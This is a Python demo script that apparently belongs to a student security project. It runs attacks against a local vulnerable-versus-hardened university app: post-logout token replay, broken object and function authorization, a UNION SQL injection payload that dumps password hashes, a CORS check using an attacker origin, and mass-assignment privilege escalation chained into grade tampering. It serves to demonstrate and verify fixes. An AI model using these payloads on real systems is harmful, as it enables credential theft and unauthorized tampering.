"""Live dual-version demonstration script for UniSecure (Vulnerable vs Hardened).

Run against a live server on http://127.0.0.1:5000 (default) while recording
the browser/terminal demo:
    python scripts/demo_dual_verification.py
"""

import json
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE_URL = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000"


def req(method: str, path: str, body: dict | None = None, headers: dict | None = None) -> tuple[int, dict, dict]:
    url = f"{BASE_URL}{path}"
    data = json.dumps(body).encode("utf-8") if body is not None else None
    hdrs = dict(headers or {})
    if body is not None:
        hdrs.setdefault("Content-Type", "application/json")
    request = urllib.request.Request(url, data=data, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(request, timeout=5) as resp:
            raw = resp.read().decode("utf-8", errors="replace")
            return resp.status, dict(resp.headers), json.loads(raw) if raw.startswith("{") else {"raw": raw}
    except urllib.error.HTTPError as err:
        raw = err.read().decode("utf-8", errors="replace")
        return err.code, dict(err.headers), json.loads(raw) if raw.startswith("{") else {"raw": raw}


def login(username: str, password: str) -> str:
    code, _, data = req("POST", "/api/auth/login", {"username": username, "password": password})
    if code != 200:
        raise RuntimeError(f"Login failed for {username}: HTTP {code} {data}")
    return data["token"]


def main() -> None:
    code, _, health = req("GET", "/api/health")
    print(f"[TARGET] {BASE_URL} -> HTTP {code} | {health}")

    bilal_jwt = login("bilal", "Student@123")
    huraira_jwt = login("huraira", "Student@123")

    # 1. VULN-01: Post-logout JWT replay
    c_out, _, _ = req("POST", "/api/auth/logout", headers={"Authorization": f"Bearer {bilal_jwt}"})
    c_rep, _, _ = req("GET", "/api/auth/me", headers={"Authorization": f"Bearer {bilal_jwt}"})
    print(f"[VULN-01] Logout={c_out}, Replay /api/auth/me={c_rep} (200=VULN, 401=HARDENED)")
    bilal_jwt = login("bilal", "Student@123")

    # 2. VULN-02: Horizontal BOLA (huraira -> bilal grades)
    c_bola, _, _ = req("GET", "/api/students/4/grades", headers={"Authorization": f"Bearer {huraira_jwt}"})
    print(f"[VULN-02] BOLA /api/students/4/grades={c_bola} (200=VULN, 403=HARDENED)")

    # 3. VULN-03: BFLA (student -> /api/admin/audit)
    c_bfla, _, _ = req("GET", "/api/admin/audit", headers={"Authorization": f"Bearer {bilal_jwt}"})
    print(f"[VULN-03] BFLA /api/admin/audit={c_bfla} (200=VULN, 403=HARDENED)")

    # 4. VULN-04: SQL Injection
    sqli = "ZZZ%' UNION SELECT 1,username,password_hash,3,role,'SQLI',1,'SQLI','SQLI',1,full_name,email FROM users--"
    c_sql, _, d_sql = req("GET", f"/api/courses?q={urllib.parse.quote(sqli)}", headers={"Authorization": f"Bearer {bilal_jwt}"})
    leaked = len([c for c in d_sql.get("courses", []) if c.get("semester") == "SQLI"])
    print(f"[VULN-04] SQLi /api/courses?q=...={c_sql}, leaked_users={leaked} (>0=VULN, 0=HARDENED)")

    # 5. VULN-07: CORS Origin reflection
    c_cors, h_cors, _ = req("GET", "/api/auth/me", headers={"Authorization": f"Bearer {bilal_jwt}", "Origin": "https://attacker.example"})
    acao = h_cors.get("Access-Control-Allow-Origin")
    print(f"[VULN-07] CORS Origin=https://attacker.example -> HTTP {c_cors}, ACAO={acao}")

    # 6. VULN-09 + Chain: Mass Assignment -> OOB Grade Tampering
    c_ma, _, _ = req("PATCH", "/api/profile", {"role": "admin"}, headers={"Authorization": f"Bearer {huraira_jwt}"})
    c_gr, _, _ = req("PATCH", "/api/grades/2", {"score": 150.0, "letter_grade": "A+", "published": True}, headers={"Authorization": f"Bearer {huraira_jwt}"})
    print(f"[VULN-09+CHAIN] MassAssign={c_ma}, Chain GradeTamper={c_gr} (200=VULN, 403=HARDENED)")


if __name__ == "__main__":
    main()
